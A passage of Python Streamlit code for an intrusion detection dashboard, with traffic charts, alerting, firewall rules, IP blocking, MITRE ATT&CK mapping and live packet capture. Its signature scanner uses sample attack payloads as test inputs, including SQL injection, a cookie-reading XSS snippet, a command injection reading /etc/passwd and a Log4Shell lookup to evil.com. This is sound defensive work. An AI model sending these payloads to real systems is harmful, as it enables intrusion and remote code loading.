          <td style="color:{TEXT_SEC}">{r['Flags']}</td>
        </tr>"""

    st.markdown(f"""
      <table class="log-table">
        <thead><tr>
          <th>Time</th><th>Source IP</th><th>Dest IP</th>
          <th>Protocol</th><th>Port</th><th>Bytes</th>
          <th>Action</th><th>Flags</th>
        </tr></thead>
        <tbody>{rows_html}</tbody>
      </table>
    </div>""", unsafe_allow_html=True)


# ══════════════════════════════════════════════════════════════════════════════
#  PAGE: TRAFFIC ANALYSIS
# ══════════════════════════════════════════════════════════════════════════════
elif page == "📊  Traffic Analysis":
    top_nav("Traffic Analysis", "Deep-dive into network traffic patterns")

    df_t = gen_traffic_series(hours=72)

    col1, col2 = st.columns(2)
    with col1:
        fig = go.Figure()
        fig.add_trace(go.Scatter(x=df_t["time"], y=df_t["inbound"],  name="Inbound",
                                  line=dict(color=CYAN,   width=2), fill="tozeroy",
                                  fillcolor="rgba(0,201,255,0.08)"))
        fig.add_trace(go.Scatter(x=df_t["time"], y=df_t["outbound"], name="Outbound",
                                  line=dict(color=PURPLE, width=2), fill="tozeroy",
                                  fillcolor="rgba(123,97,255,0.08)"))
        apply_theme(fig, height=260, title=dict(text="Inbound vs Outbound (72h)",
                    font=dict(color=TEXT_PRI, size=12), x=0))
        st.plotly_chart(fig, use_container_width=True, config={"displayModeBar": False})

    with col2:
        hours  = list(range(24))
        volume = [random.randint(100,900) for _ in hours]
        fig2 = go.Figure(go.Bar(x=hours, y=volume,
                                marker=dict(color=volume, colorscale=[[0,PURPLE],[1,CYAN]]),
                                hovertemplate="Hour %{x}: %{y}MB<extra></extra>"))
        apply_theme(fig2, height=260, title=dict(text="Hourly Traffic Volume (avg)",
                    font=dict(color=TEXT_PRI, size=12), x=0),
                    xaxis=dict(title="Hour of Day", gridcolor=BORDER),
                    yaxis=dict(title="MB", gridcolor=BORDER))
        st.plotly_chart(fig2, use_container_width=True, config={"displayModeBar": False})

    col3, col4 = st.columns([3, 2])
    with col3:
        # Attack type distribution over time (stacked area)
        t  = pd.date_range(end=datetime.now(), periods=48, freq="30min")
        fig3 = go.Figure()
        attack_types = {"Normal":GREEN,"DoS":RED,"Probe":ORANGE,"R2L":YELLOW,"U2R":PURPLE}
        base_vals    = [800, 60, 30, 8, 3]
        for (name, color), base in zip(attack_types.items(), base_vals):
            vals = [max(0, int(base + random.gauss(0, base*0.2))) for _ in t]
            fig3.add_trace(go.Scatter(x=t, y=vals, name=name, stackgroup="one",
                                       line=dict(color=color, width=0),
                                       fillcolor=f"{color}80" if color.startswith("#") and len(color) == 7 else color,
                                       hovertemplate=f"{name}: %{{y}}<extra></extra>"))
        apply_theme(fig3, height=300,
            title=dict(text="Attack Type Distribution (48h stacked)",
                       font=dict(color=TEXT_PRI,size=12), x=0))
        st.plotly_chart(fig3, use_container_width=True, config={"displayModeBar": False})

    with col4:
        fig4 = go.Figure(go.Pie(
            labels=list(attack_types.keys()),
            values=[125973 * v / sum(base_vals) for v in base_vals],
            hole=0.52, marker=dict(colors=list(attack_types.values()),
                                   line=dict(color=BG, width=2)),
            textinfo="percent", textposition="inside",
            textfont=dict(color=TEXT_PRI, size=10),
            hovertemplate="<b>%{label}</b>: %{value:.0f} samples (%{percent})<extra></extra>"
        ))
        apply_theme(fig4, height=300,
            title=dict(text="NSL-KDD Class Distribution",
                       font=dict(color=TEXT_PRI,size=12), x=0),
            margin=dict(l=20, r=20, t=50, b=40),
            showlegend=True,
            legend=dict(orientation="h", y=-0.12, x=0.5, xanchor="center",
                        font=dict(color=TEXT_SEC, size=10)))
        st.plotly_chart(fig4, use_container_width=True, config={"displayModeBar": False})


# ══════════════════════════════════════════════════════════════════════════════
#  PAGE: THREATS & ALERTS
# ══════════════════════════════════════════════════════════════════════════════
elif page == "🛡️  Threats & Alerts":
    top_nav("Threats & Alerts", "Security events and intrusion alerts")

    # Summary row
    c1, c2, c3, c4 = st.columns(4)
    with c1: st.markdown(kpi_card("Critical Alerts",   "12",    "▲4 today",  "neg",  "🔴", "red"),    unsafe_allow_html=True)
    with c2: st.markdown(kpi_card("Warnings",          "38",    "▼2 vs avg", "pos",  "🟠", "orange"), unsafe_allow_html=True)
    with c3: st.markdown(kpi_card("IPs Blocked",       "156",   "▲21 today", "neg",  "🚫", "purple"), unsafe_allow_html=True)
    with c4: st.markdown(kpi_card("False Positives",   "3.2%",  "▼0.5%",     "pos",  "✅", "green"),  unsafe_allow_html=True)

    st.markdown("<div style='height:16px'></div>", unsafe_allow_html=True)

    col_feed, col_chart = st.columns([4, 5])

    with col_feed:
        st.markdown(f"""
        <div class="panel">
        <div style="display:flex;justify-content:space-between;margin-bottom:14px;">
          <span class="panel-title" style="margin:0">🚨 All Alerts</span>
          <span><span class="live-dot"></span><span class="live-badge">LIVE</span></span>
        </div>""", unsafe_allow_html=True)
        for sev, title, desc, ago, cls, icon in ALERTS:
            sev_color = {"CRITICAL":RED,"WARNING":ORANGE,"INFO":YELLOW,"OK":GREEN}.get(sev,CYAN)
            st.markdown(f"""
            <div class="alert-item {cls}" style="margin-bottom:8px;">
              <div style="flex:1">
                <div style="display:flex;justify-content:space-between;align-items:center;">
                  <span class="alert-title">{icon} {title}</span>
                  <span style="font-size:0.65rem;padding:2px 7px;border-radius:12px;
                       background:rgba(0,0,0,0.3);color:{sev_color};font-weight:700;">
                    {sev}
                  </span>
                </div>
                <div class="alert-time" style="margin-top:4px;">{desc}</div>
                <div class="alert-time">{ago}</div>
              </div>
            </div>""", unsafe_allow_html=True)
        st.markdown("</div>", unsafe_allow_html=True)

    with col_chart:
        # Threat timeline
        t  = pd.date_range(end=datetime.now(), periods=24, freq="1H")
        fig = go.Figure()
        for label, color, vals in [
            ("Critical", RED,    [random.randint(0,5)  for _ in t]),
            ("Warning",  ORANGE, [random.randint(2,15) for _ in t]),
            ("Info",     YELLOW, [random.randint(5,25) for _ in t]),
        ]:
            fig.add_trace(go.Bar(x=t, y=vals, name=label,
                                  marker_color=color,
                                  hovertemplate=f"{label}: %{{y}}<extra></extra>"))
        fig.update_layout(barmode="stack")
        apply_theme(fig, height=300,
            title=dict(text="Alert Timeline (last 24h)", font=dict(color=TEXT_PRI,size=12), x=0))
        st.plotly_chart(fig, use_container_width=True, config={"displayModeBar": False})

        # Attack type breakdown
        atk_types = ["DoS","Probe","R2L","U2R","DDoS","Brute Force"]
        atk_counts = [247, 89, 34, 12, 198, 67]
        atk_colors = [RED, ORANGE, YELLOW, PURPLE, "#FF6B6B", CYAN]
        fig2 = go.Figure(go.Bar(
            y=atk_types, x=atk_counts, orientation="h",
            marker=dict(color=atk_colors, line=dict(color="rgba(0,0,0,0)")),
            text=atk_counts, textposition="outside",
            textfont=dict(color=TEXT_SEC, size=10),
            hovertemplate="<b>%{y}</b>: %{x} events<extra></extra>"
        ))
        apply_theme(fig2, height=220,
            title=dict(text="Attack Type Breakdown", font=dict(color=TEXT_PRI,size=12), x=0),
            xaxis=dict(showgrid=False, showticklabels=False))
        st.plotly_chart(fig2, use_container_width=True, config={"displayModeBar": False})

    # ── Automated Alerting, Firewall Rules & Incident Report ──────────────────
    st.markdown("<div style='height:12px'></div>", unsafe_allow_html=True)
    col_fw, col_alrt = st.columns(2)

    with col_fw:
        from src.utils.alerting import generate_firewall_rules, generate_incident_report_html
        st.markdown(f'<div class="panel"><div class="panel-title">🧱 Firewall Rule Generator & Incident Report</div>',
                    unsafe_allow_html=True)
        fw_os = st.radio("Target OS", ["Windows (netsh)", "Linux (iptables)"], horizontal=True)
        offending_ips = ["192.168.1.45", "10.0.0.14", "185.23.44.12"]
        fw_rules = generate_firewall_rules(
            offending_ips,
            os_type="linux" if "Linux" in fw_os else "windows"
        )
        st.code("\n".join(fw_rules), language="powershell" if "Windows" in fw_os else "bash")

        metrics_df = pd.read_csv(RESULTS_DIR / "model_comparison.csv", index_col=0) if (RESULTS_DIR / "model_comparison.csv").exists() else None
        report_html = generate_incident_report_html(
            attack_counts={"DoS": 247, "Probe": 89, "R2L": 34, "U2R": 12, "DDoS": 198},
            top_ips=gen_top_ips(),
            model_metrics=metrics_df,
            firewall_rules=fw_rules,
        )
        st.download_button(
            "📄 Export Incident Report (HTML)",
            data=report_html.encode("utf-8"),
            file_name=f"nids_incident_report_{datetime.now().strftime('%Y%m%d_%H%M')}.html",
            mime="text/html",
            use_container_width=True,
        )
        st.markdown("</div>", unsafe_allow_html=True)

    with col_alrt:
        from src.utils.alerting import send_slack_alert, send_telegram_alert, send_email_alert
        st.markdown(f'<div class="panel"><div class="panel-title">🔔 Automated Alerting (Slack / Telegram / Email)</div>',
                    unsafe_allow_html=True)
        alert_ch = st.selectbox("Alert Channel", ["Slack Webhook", "Telegram Bot", "SMTP Email"])
        if alert_ch == "Slack Webhook":
            wh_url = st.text_input("Slack Webhook URL", placeholder="https://hooks.slack.com/services/...")
            if st.button("Send Test Alert", key="slack_btn"):
                ok, msg = send_slack_alert(wh_url, "NIDS Critical Alert", "DoS attack detected from 192.168.1.45")
                st.success(msg) if ok else st.error(msg)
        elif alert_ch == "Telegram Bot":
            tg_tok = st.text_input("Bot Token", type="password")
            tg_cid = st.text_input("Chat ID")
            if st.button("Send Test Alert", key="tg_btn"):
                ok, msg = send_telegram_alert(tg_tok, tg_cid, "NIDS Critical Alert", "DoS attack detected from 192.168.1.45")
                st.success(msg) if ok else st.error(msg)
        else:
            smtp_host = st.text_input("SMTP Host", value="smtp.gmail.com")
            smtp_port = st.number_input("SMTP SSL Port", value=465)
            sender_em = st.text_input("Sender Email")
            app_pwd   = st.text_input("App Password", type="password")
            recip_em  = st.text_input("Recipient Email")
            if st.button("Send Test Alert", key="email_btn"):
                ok, msg = send_email_alert(smtp_host, smtp_port, sender_em, app_pwd, recip_em,
                                           "NIDS Critical Alert", "DoS attack detected from 192.168.1.45")
                st.success(msg) if ok else st.error(msg)
        st.markdown("</div>", unsafe_allow_html=True)

    # ── Threat Intel (IP Reputation), Active IPS Blocklist & DNS/DGA Inspector ─
    st.markdown("<div style='height:12px'></div>", unsafe_allow_html=True)
    col_intel, col_ips_mgr, col_dga = st.columns(3)

    with col_intel:
        from src.utils.mitre_mapping import check_ip_reputation
        st.markdown(f'<div class="panel"><div class="panel-title">🌐 IP Reputation Lookup</div>', unsafe_allow_html=True)
        lookup_ip = st.text_input("IP Address", value="185.23.44.12", key="intel_ip")
        abuse_key = st.text_input("AbuseIPDB API Key (optional)", type="password", key="intel_key")
        if st.button("Check IP Reputation", key="intel_btn", use_container_width=True):
            res = check_ip_reputation(lookup_ip, abuse_key)
            if not res["valid"]:
                st.error("Invalid IP address.")
            else:
                r_clr = RED if res["risk_score"] >= 50 else (ORANGE if res["risk_score"] >= 15 else GREEN)
                st.markdown(
                    f'<div style="padding:10px;background:{CARD_ALT};border-radius:6px;border-left:3px solid {r_clr};font-size:0.8rem;">'
                    f'<b>Status:</b> <span style="color:{r_clr}">{res["status"]}</span><br>'
                    f'<b>Risk Score:</b> {res["risk_score"]}/100<br>'
                    f'<b>Source:</b> {res["source"]}</div>',
                    unsafe_allow_html=True,
                )
        st.markdown("</div>", unsafe_allow_html=True)

    with col_ips_mgr:
        from src.utils.audit_db import block_ip, unblock_ip, get_blocked_ips, ROLE_PERMISSIONS
        st.markdown(f'<div class="panel"><div class="panel-title">🛑 Active IPS Blocklist</div>', unsafe_allow_html=True)
        ips_ip = st.text_input("Target IP", value="192.168.1.45", key="ips_ip")
        ips_rsn = st.text_input("Reason", value="PortScan / DoS", key="ips_rsn")
        can_blk = ROLE_PERMISSIONS.get(st.session_state.get("auth_role", ""), {}).get("can_block_ip", False)
        b1, b2 = st.columns(2)
        with b1:
            if st.button("Block IP", key="blk_btn", use_container_width=True):
                if not can_blk:
                    st.error("L2 Responder or L3 Admin role required to block IPs.")
                else:
                    block_ip(ips_ip, ips_rsn, blocked_by=st.session_state.get("auth_user", "admin"))
                    st.success(f"Blocked {ips_ip}")
        with b2:
            if st.button("Unblock IP", key="unblk_btn", use_container_width=True):
                if not can_blk:
                    st.error("L2 Responder or L3 Admin role required to unblock IPs.")
                else:
                    unblock_ip(ips_ip, unblocked_by=st.session_state.get("auth_user", "admin"))
                    st.info(f"Unblocked {ips_ip}")
        df_blk = get_blocked_ips()
        if not df_blk.empty:
            st.dataframe(df_blk[["ip", "reason", "blocked_at"]], use_container_width=True, height=130)
        else:
            st.caption("No IPs currently blocked.")
        st.markdown("</div>", unsafe_allow_html=True)

    with col_dga:
        from src.utils.dns_tls_inspector import inspect_domain_dga
        st.markdown(f'<div class="panel"><div class="panel-title">🔍 DNS Tunneling / DGA Detector</div>', unsafe_allow_html=True)
        dom_in = st.text_input("Domain / Subdomain", value="xk9q2m8z1p4w7v9r2t5.evil.com", key="dga_dom")
        if st.button("Inspect Domain", key="dga_btn", use_container_width=True):
            dres = inspect_domain_dga(dom_in)
            d_clr = RED if dres["is_suspicious"] else GREEN
            st.markdown(
                f'<div style="padding:10px;background:{CARD_ALT};border-radius:6px;border-left:3px solid {d_clr};font-size:0.8rem;">'
                f'<b>Verdict:</b> <span style="color:{d_clr}">{dres["verdict"]}</span><br>'
                f'<b>Entropy:</b> {dres["entropy"]} bits | <b>Len:</b> {dres["length"]}<br>'
                f'<b>Notes:</b> {", ".join(dres["reasons"])}</div>',
                unsafe_allow_html=True,
            )
        st.markdown("</div>", unsafe_allow_html=True)

    # ── Hybrid Security Layer: Signature DPI, SIEM Correlation & Honeypot ─────
    st.markdown("<div style='height:12px'></div>", unsafe_allow_html=True)
    col_dpi, col_siem, col_hp = st.columns(3)

    with col_dpi:
        from src.utils.signature_engine import inspect_payload_signatures
        st.markdown(f'<div class="panel"><div class="panel-title">🔬 Signature DPI Scanner</div>', unsafe_allow_html=True)
        dpi_preset = st.selectbox(
            "Sample Payload",
            ["Custom", "SQL Injection", "XSS", "OS Command Injection", "Log4Shell", "Benign Request"],
            key="dpi_preset",
        )
        preset_map = {
            "SQL Injection": "GET /login?user=admin' OR 1=1-- HTTP/1.1",
            "XSS": "<script>alert(document.cookie)</script>",
            "OS Command Injection": "ping 127.0.0.1; cat /etc/passwd",
            "Log4Shell": "${jndi:ldap://evil.com/a}",
            "Benign Request": "GET /index.html HTTP/1.1",
        }
        dpi_payload = st.text_area(
            "Payload / HTTP Request",
            value=preset_map.get(dpi_preset, "GET /login?user=admin' OR 1=1-- HTTP/1.1"),
            height=70,
            key="dpi_txt",
        )
        dpi_syn = st.number_input("SYN Rate (pkts/s)", 0, 5000, 5, key="dpi_syn")
        if st.button("Scan Payload", key="dpi_btn", use_container_width=True):
            sres = inspect_payload_signatures(dpi_payload, syn_count=dpi_syn)
            if sres["is_malicious"]:
                st.error(f"🚨 {sres['match_count']} Signature(s) Matched ({sres['highest_severity']})")
                for m in sres["matched_rules"]:
                    st.caption(f"• `{m['rule_id']}` **{m['name']}** (`{m['mitre_id']}`)")
            else:
                st.success("✅ Clean payload — no known attack signatures matched.")
        st.markdown("</div>", unsafe_allow_html=True)

    with col_siem:
        from src.utils.signature_engine import correlate_siem_events
        from src.utils.audit_db import get_audit_logs
        st.markdown(f'<div class="panel"><div class="panel-title">🔗 SIEM Kill-Chain Correlator</div>', unsafe_allow_html=True)
        siem_mode = st.radio("Event Source", ["Live Audit DB", "Simulated Attack Chain"], horizontal=True, key="siem_src")
        if st.button("Correlate Events", key="siem_btn", use_container_width=True):
            if siem_mode == "Live Audit DB":
                ev_df = get_audit_logs(limit=200)
            else:
                ev_df = pd.DataFrame([
                    {"source_ip": "185.23.44.12", "prediction": "Probe"},
                    {"source_ip": "185.23.44.12", "prediction": "Brute Force"},
                    {"source_ip": "185.23.44.12", "prediction": "DoS"},
                    {"source_ip": "10.0.0.5", "prediction": "Normal"},
                ])
            incidents = correlate_siem_events(ev_df)
            if not incidents:
                st.info("No multi-stage kill-chain incidents detected.")
            else:
                for inc in incidents:
                    st.error(f"🔥 **{inc['source_ip']}** ({inc['kill_chain_severity']})")
                    st.caption(f"Stages: {' → '.join(inc['stages_observed'])} ({inc['event_count']} events)")
        st.markdown("</div>", unsafe_allow_html=True)

    with col_hp:
        from src.utils.signature_engine import HONEYPOT_DECOY_PORTS, record_honeypot_hit
        from src.utils.audit_db import log_event
        st.markdown(f'<div class="panel"><div class="panel-title">🍯 Honeypot Decoy Trap</div>', unsafe_allow_html=True)
        hp_ip = st.text_input("Attacker IP", value="194.26.135.84", key="hp_ip")
        hp_port = st.selectbox(
            "Decoy Service Port",
            list(HONEYPOT_DECOY_PORTS.keys()),
            format_func=lambda p: f"{p} ({HONEYPOT_DECOY_PORTS[p]})",
            key="hp_port",
        )
        if st.button("Simulate Trap Hit", key="hp_btn", use_container_width=True):
            hit = record_honeypot_hit(hp_ip, hp_port, payload="root / admin123")
            log_event(
                username=st.session_state.get("auth_user", "admin"),
                event_type="HONEYPOT_HIT",
                source_ip=hit["source_ip"],
                prediction=hit["decoy_service"],
                confidence=1.0,
                mitre_id=hit["mitre_id"],
                action_taken="TRAP_LOGGED",
            )
            st.warning(f"🍯 Trapped **{hit['source_ip']}** on `{hit['decoy_port']}` ({hit['decoy_service']}) — logged to Audit DB.")
        st.markdown("</div>", unsafe_allow_html=True)


# ══════════════════════════════════════════════════════════════════════════════
#  PAGE: MITRE ATT&CK
# ══════════════════════════════════════════════════════════════════════════════
elif page == "🎯  MITRE ATT&CK":
    top_nav("MITRE ATT&CK Threat Mapping", "Enterprise ATT&CK Matrix mapped to NIDS detections (attack.mitre.org)")

    from src.utils.mitre_mapping import MITRE_MAP, get_mitre_info, get_mitre_matrix_summary
    from src.utils.audit_db import get_audit_logs

    matrix = get_mitre_matrix_summary()
    df_audit = get_audit_logs(limit=200)
    mapped_hits = df_audit[df_audit["mitre_id"].fillna("").str.startswith("T")] if not df_audit.empty else pd.DataFrame()

    # ── Top KPIs ──────────────────────────────────────────────────────────────
    k1, k2, k3, k4 = st.columns(4)
    crit_cnt = sum(1 for k, v in MITRE_MAP.items() if k != "Normal" and v["severity"] == "CRITICAL")
    with k1: st.markdown(kpi_card("Tactics Covered",   str(len(matrix)), "Enterprise ATT&CK", "pos", "🎯", "cyan"),   unsafe_allow_html=True)
    with k2: st.markdown(kpi_card("Attack Classes",    str(len(MITRE_MAP)-1), "NSL-KDD + CICIDS", "pos", "🧩", "purple"), unsafe_allow_html=True)
    with k3: st.markdown(kpi_card("Critical Techniques", str(crit_cnt), "High-Impact TTPs", "neg", "🔥", "red"),    unsafe_allow_html=True)
    with k4: st.markdown(kpi_card("Live Audit Hits",   str(len(mapped_hits)), "Logged in SQLite", "pos", "📜", "green"),  unsafe_allow_html=True)

    st.markdown("<div style='height:14px'></div>", unsafe_allow_html=True)

    # ── Visual MITRE ATT&CK Matrix ────────────────────────────────────────────
    st.markdown(f"""
    <div class="panel">
      <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:12px;">
        <span class="panel-title" style="margin:0">🗺️ MITRE ATT&amp;CK Enterprise Matrix (Network Intrusion Coverage)</span>
        <a href="https://attack.mitre.org/" target="_blank" style="font-size:0.75rem;color:{CYAN};text-decoration:none;">
          attack.mitre.org ↗
        </a>
      </div>
    </div>""", unsafe_allow_html=True)

    m_cols = st.columns(len(matrix))
    for col, tac in zip(m_cols, matrix):
        with col:
            cards_html = ""
            for atk in tac["attacks"]:
                info = get_mitre_info(atk)
                sev_clr = {"CRITICAL": RED, "HIGH": ORANGE, "MEDIUM": YELLOW}.get(info["severity"], CYAN)
                url = info.get("url", "https://attack.mitre.org/")
                cards_html += (
                    f'<a href="{url}" target="_blank" style="text-decoration:none;display:block;">'
                    f'<div style="background:{CARD_ALT};border:1px solid {BORDER};border-left:3px solid {sev_clr};'
                    f'border-radius:6px;padding:8px;margin-bottom:8px;">'
                    f'<div style="font-size:0.68rem;color:{CYAN};font-weight:700;">{info["technique_id"]}</div>'
                    f'<div style="font-size:0.74rem;color:{TEXT_PRI};font-weight:600;margin:2px 0;">{atk}</div>'
                    f'<div style="font-size:0.65rem;color:{TEXT_SEC};">{info["technique"]}</div>'
                    f'</div></a>'
                )
            tactic_box = (
                f'<div style="background:{CARD_BG};border:1px solid {BORDER};border-radius:8px;padding:10px;min-height:210px;">'
                f'<div style="font-size:0.65rem;color:{PURPLE};font-weight:700;">{tac["tactic_id"]}</div>'
                f'<div style="font-size:0.78rem;color:{TEXT_PRI};font-weight:700;'
                f'border-bottom:1px solid {BORDER};padding-bottom:6px;margin-bottom:8px;">{tac["tactic"]}</div>'
                f'{cards_html}</div>'
            )
            st.markdown(tactic_box, unsafe_allow_html=True)

    st.markdown("<div style='height:14px'></div>", unsafe_allow_html=True)

    # ── Interactive Threat Lookup + Tactic Hit Chart ──────────────────────────
    col_map_l, col_map_r = st.columns([5, 5])

    with col_map_l:
        st.markdown(f'<div class="panel"><div class="panel-title">🔎 Threat-to-MITRE Technique Inspector</div>',
                    unsafe_allow_html=True)
        atk_choice = st.selectbox(
            "Select Detected Threat / Attack Class",
            [k for k in MITRE_MAP.keys() if k != "Normal"],
            key="mitre_sel",
        )
        custom_lbl = st.text_input("Or enter custom alert label (optional)", placeholder="e.g. PortScan, DoS, Brute Force", key="mitre_cust")
        target_lbl = custom_lbl.strip() if custom_lbl.strip() else atk_choice
        minfo = get_mitre_info(target_lbl)
        s_clr = {"CRITICAL": RED, "HIGH": ORANGE, "MEDIUM": YELLOW}.get(minfo["severity"], CYAN)
        st.markdown(f"""
        <div style="background:{CARD_ALT};border:1px solid {BORDER};border-left:4px solid {s_clr};
             border-radius:8px;padding:14px;margin-top:8px;font-size:0.82rem;">
          <div style="display:flex;justify-content:space-between;align-items:center;">
            <span style="font-size:1rem;font-weight:700;color:{CYAN};">{minfo['technique_id']} — {minfo['technique']}</span>
            <span class="badge" style="border:1px solid {s_clr};color:{s_clr};">{minfo['severity']}</span>
          </div>
          <div style="color:{TEXT_SEC};margin:6px 0;"><b>Tactic:</b> {minfo['tactic']}</div>
          <div style="color:{TEXT_SEC};margin:6px 0;"><b>Data Sources:</b> {minfo.get('data_sources', 'Network Traffic Flow')}</div>
          <div style="color:{TEXT_PRI};margin:8px 0;"><b>🛡️ Recommended Mitigation:</b> {minfo['mitigation']}</div>
          <a href="{minfo.get('url', 'https://attack.mitre.org/')}" target="_blank" style="color:{CYAN};font-size:0.78rem;">
            View official documentation on attack.mitre.org ↗
          </a>
        </div>""", unsafe_allow_html=True)
        st.markdown("</div>", unsafe_allow_html=True)

    with col_map_r:
        st.markdown(f'<div class="panel"><div class="panel-title">📊 Technique Frequency (Audit &amp; Baseline)</div>',
                    unsafe_allow_html=True)
        if not mapped_hits.empty:
            counts = mapped_hits["mitre_id"].value_counts()
            fig_m = go.Figure(go.Bar(
                x=counts.index.tolist(), y=counts.values.tolist(),
                marker=dict(color=CYAN),
                text=counts.values.tolist(), textposition="outside",
            ))
            apply_theme(fig_m, height=250,
                title=dict(text="Live Audit Detections by MITRE ID", font=dict(color=TEXT_PRI, size=11), x=0))
        else:
            demo_ids = ["T1498 (DoS)", "T1046 (Probe)", "T1110 (BruteForce)", "T1190 (Web/R2L)", "T1068 (U2R)"]
            demo_vals = [247, 89, 67, 34, 12]
            fig_m = go.Figure(go.Bar(
                x=demo_ids, y=demo_vals,
                marker=dict(color=[RED, ORANGE, YELLOW, PURPLE, CYAN]),
                text=demo_vals, textposition="outside",
            ))
            apply_theme(fig_m, height=250,
                title=dict(text="Baseline Threat Detections by MITRE Technique", font=dict(color=TEXT_PRI, size=11), x=0))
        st.plotly_chart(fig_m, use_container_width=True, config={"displayModeBar": False})
        st.markdown("</div>", unsafe_allow_html=True)


# ══════════════════════════════════════════════════════════════════════════════
#  PAGE: GEO MAP
# ══════════════════════════════════════════════════════════════════════════════
elif page == "🌐  Geo Map":
    top_nav("Geo Attack Map", "Geographic origin of network threats")

    # Full-width large map
    fig = go.Figure()
    fig.add_trace(go.Choropleth(
        locations=GEO_DATA["iso"], z=GEO_DATA["attacks"],
        colorscale=[[0,"#1A2035"],[0.3,"#4A1035"],[0.7,"#8B1A1A"],[1,RED]],
        colorbar=dict(title="Attacks", tickfont=dict(color=TEXT_SEC),
                      bgcolor="rgba(0,0,0,0)", outlinecolor=BORDER),
        marker_line_color=BORDER, marker_line_width=0.5,
        hovertemplate="<b>%{location}</b><br>Attacks: %{z:,}<extra></extra>"
    ))
    fig.add_trace(go.Scattergeo(
        lat=GEO_DATA["lat"], lon=GEO_DATA["lon"], text=GEO_DATA["country"],
        mode="markers+text", textposition="bottom right",
        textfont=dict(color=TEXT_PRI, size=9),
        marker=dict(size=GEO_DATA["attacks"]/80, color=RED, opacity=0.8,
                    line=dict(color=ORANGE, width=1.5)),
        hovertemplate="<b>%{text}</b><br>Attacks: %{marker.size:.0f}×<extra></extra>"
    ))
    fig.update_geos(
        bgcolor=BG, showland=True, landcolor="#0F1E35",
        showocean=True, oceancolor="#080D18",
        showframe=False, showcoastlines=True,
        coastlinecolor=BORDER, projection_type="natural earth"
    )
    apply_theme(fig, height=480)
    st.markdown(f"""
    <div class="panel">
      <div style="display:flex;justify-content:space-between;margin-bottom:8px;">
        <span class="panel-title" style="margin:0">🌐 Global Attack Origin Map</span>
        <span><span class="live-dot"></span><span class="live-badge">LIVE THREATS</span></span>
      </div>
    </div>""", unsafe_allow_html=True)
    st.plotly_chart(fig, use_container_width=True, config={"displayModeBar": False})

    col1, col2 = st.columns(2)
    with col1:
        st.markdown(f'<div class="panel"><div class="panel-title">🏴 Top Attacking Countries</div>', unsafe_allow_html=True)
        for i, (_, row) in enumerate(GEO_DATA.sort_values("attacks", ascending=False).iterrows()):
            pct = int(row["attacks"] / GEO_DATA["attacks"].max() * 100)
            st.markdown(f"""
            <div style="margin-bottom:10px;">
              <div style="display:flex;justify-content:space-between;margin-bottom:4px;">
                <span style="font-size:0.8rem;color:{TEXT_PRI};">#{i+1} {row['country']}</span>
                <span style="font-size:0.75rem;color:{RED};font-weight:600;">{row['attacks']:,}</span>
              </div>
              <div class="mini-bar-wrap">
                <div class="mini-bar" style="width:{pct}%;background:linear-gradient(90deg,{ORANGE},{RED});"></div>
              </div>
            </div>""", unsafe_allow_html=True)
        st.markdown("</div>", unsafe_allow_html=True)

    with col2:
        fig3 = go.Figure(go.Bar(
            x=GEO_DATA["country"], y=GEO_DATA["attacks"],
            marker=dict(color=GEO_DATA["attacks"],
                        colorscale=[[0,PURPLE],[0.5,ORANGE],[1,RED]],
                        line=dict(color="rgba(0,0,0,0)")),
            hovertemplate="<b>%{x}</b>: %{y:,} attacks<extra></extra>"
        ))
        apply_theme(fig3, height=280,
            title=dict(text="Attack Volume by Country", font=dict(color=TEXT_PRI,size=12), x=0),
            xaxis=dict(tickangle=-30))
        st.plotly_chart(fig3, use_container_width=True, config={"displayModeBar": False})


# ══════════════════════════════════════════════════════════════════════════════
#  PAGE: TRAFFIC LOGS
# ══════════════════════════════════════════════════════════════════════════════
elif page == "📋  Traffic Logs":
    top_nav("Traffic Logs", "Detailed per-flow network log viewer & Live Scapy Capture")

    log_src = st.radio(
        "Log Source",
        ["Simulated SOC Feed", "📡 Live Scapy Packet Capture", "📜 SQLite Audit Trail"],
        horizontal=True,
    )

    if log_src == "📜 SQLite Audit Trail":
        from src.utils.audit_db import get_audit_logs
        df_audit = get_audit_logs(limit=100)
        if df_audit.empty:
            st.info("No audit events recorded yet. Run a prediction or block an IP to populate the audit trail.")
        else:
            st.dataframe(df_audit, use_container_width=True)
        st.stop()

    if log_src == "📡 Live Scapy Packet Capture":
        c_cap1, c_cap2, c_cap3 = st.columns(3)
        with c_cap1: pkt_count = st.slider("Packet Count", 10, 100, 25)
        with c_cap2: cap_tout  = st.slider("Timeout (sec)", 3, 20, 6)
        with c_cap3: cap_iface = st.text_input("Interface (optional)", placeholder="Default")

        if st.button("📡 Capture Live Packets", type="primary"):
            try:
                from src.utils.live_sniffer import (
                    capture_live_packets, packets_to_flows, capture_live_flows_psutil
                )
                capture_mode = "Scapy Raw Packets"
                try:
                    with st.spinner(f"Sniffing up to {pkt_count} packets ({cap_tout}s)..."):
                        pkts = capture_live_packets(count=pkt_count, timeout=cap_tout, iface=cap_iface or None)
                        df_feat, df_meta = packets_to_flows(pkts)
                except Exception:
                    capture_mode = "Live OS Socket Connections (psutil fallback — no Admin/Npcap needed)"
                    df_feat, df_meta = capture_live_flows_psutil(limit=pkt_count)

                if df_meta.empty:
                    st.warning("No active IP connections/packets found.")
                else:
                    if (MODELS_DIR / "random_forest.pkl").exists() and (MODELS_DIR / "preprocessor.pkl").exists():
                        from src.utils.mitre_mapping import get_mitre_info
                        from src.utils.audit_db import log_event
                        ml_cap = joblib.load(MODELS_DIR / "random_forest.pkl")
                        pr_cap = joblib.load(MODELS_DIR / "preprocessor.pkl")
                        preds = pr_cap.target_encoder.inverse_transform(ml_cap.predict(pr_cap.transform(df_feat)))
                        actions = []
                        mitre_ids = []
                        for idx_row, p in enumerate(preds):
                            m_info = get_mitre_info(p)
                            m_id = m_info["technique_id"]
                            mitre_ids.append(m_id)
                            if str(p).lower() == "normal":
                                actions.append("ALLOW")
                            else:
                                actions.append(f"BLOCK ({p} · {m_id})")
                                src_ip = str(df_meta.iloc[idx_row]["Source IP"])
                                log_event(
                                    username=st.session_state.get("auth_user", "admin"),
                                    event_type="LIVE_CAPTURE",
                                    source_ip=src_ip,
                                    prediction=str(p),
                                    confidence=1.0,
                                    mitre_id=m_id,
                                    action_taken="BLOCK",
                                )
                        df_meta["Action"] = actions
                        df_meta["MITRE"] = mitre_ids
                    else:
                        df_meta["Action"] = "MONITOR"
                        df_meta["MITRE"] = "—"
                    st.session_state["live_logs_df"] = df_meta
                    st.success(f"Captured {len(df_meta)} live flows via {capture_mode} (auto-mapped to MITRE ATT&CK).")
            except Exception as e:
                st.error(f"Live capture error: {e}")

